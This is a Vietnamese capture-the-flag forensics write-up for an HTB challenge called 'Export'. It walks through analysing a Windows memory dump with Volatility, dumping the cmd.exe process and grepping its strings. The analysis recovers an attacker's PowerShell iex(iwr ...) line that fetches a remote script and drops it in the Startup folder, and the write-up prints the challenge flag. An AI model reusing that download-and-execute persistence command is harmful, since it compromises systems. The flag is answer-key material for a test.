---
title: "Export"
description: "We spotted a suspicious connection to one of our servers, and immediately took a memory dump. Can you figure out what the attackers were up to?"
pubDate: 2026-04-05
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file memory dump `dump.raw`.
* **Description:** Chúng tôi phát hiện một kết nối đáng ngờ tới một trong các server và lập tức dump memory. Bạn có thể tìm ra attacker đang định làm gì không?
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### VOL 3 SUCKS
Khi được cho một file memory dump, công cụ tốt nhất ta có thể dùng là `Volatility`.
* **Lưu ý:** Mình dùng `Volatility 3`, tuy nhiên với bài này cá nhân mình khuyên nên dùng `Volatility 2`.

Đầu tiên chạy `windows.pstree` để xem cây tiến trình và xác định các rela bất thường:

![](/images/posts/export/2026-04-01_08-54.png)

![](/images/posts/export/2026-04-01_08-55.png)

Như chúng ta có thể thấy, không có gì khả nghi ngoài process `cmd.exe`. Để kiểm tra, mình chạy tiếp `windows.cmdline` và `windows.cmdscan` xem có lệnh độc hại nào không. Tuy nhiên `cmdline` không ra gì cả, còn `cmdscan` thì không chạy được do phiên bản Windows không được hỗ trợ:

![](/images/posts/export/2026-04-01_08-56.png)

![](/images/posts/export/2026-04-05_19-10.png)

Khá bực nên mình quay lại `pstree` cả mấy tiếng nhưng vẫn không ra gì. Cuối cùng mình quyết định dump toàn bộ process `cmd.exe` ra để phân tích.

Ta có thể dump cả process bằng `PID` của nó. Từ `pstree` ta đã có đủ thông tin, PID của `cmd.exe` là 1640, ta dump bằng lệnh:

```bash
mkdir output
vol -f dump.raw -o output windows.memmap --pid=1640 --dump
```

![](/images/posts/export/2026-04-05_19-17.png)

Sau khi có file dump của process, mình kết hợp `strings` và `grep` để tìm các từ khóa như `iex`, `powershell`, ...
```bash
strings pid.1640.dmp | grep -Ei "iex|powershell|HTB|Invoke-Request"
```

Ở đây khá may mắn khi thấy ngay lệnh khả nghi nằm ngay đầu:

![](/images/posts/export/2026-04-05_19-21.png)

```bash
iex(iwr "http%3A%2F%2Fbit.ly%2FSFRCe1cxTmQwd3NfZjByM05zMUNTXzNIP30%3D.ps1")  Menu\Programs\Startup\3usy12fv.ps1
```

Ta thấy URL đã bị encode cũng có dạng chuỗi base64, decode bằng CyberChef là ra flag.
![](/images/posts/export/2026-04-05_19-31.png)
![](/images/posts/export/2026-04-05_19-32.png)

Dù writeup nhìn khá ngắn, bài này tốn kha khá thời gian đối với mình. Nhưng sau khi giải xong bằng `Vol 3`, mình thử lại bằng `Vol 2` thì nó cho chạy `cmdscan` luôn chứ không phải dump process cmd rồi grep strings cầu trời cho flag hiện ra. xD hiện đại hại điện right?

## 3. Solution
1. **Kết quả:** Flag là `HTB{W1Nd0ws_f0r3Ns1CS_3H?}`
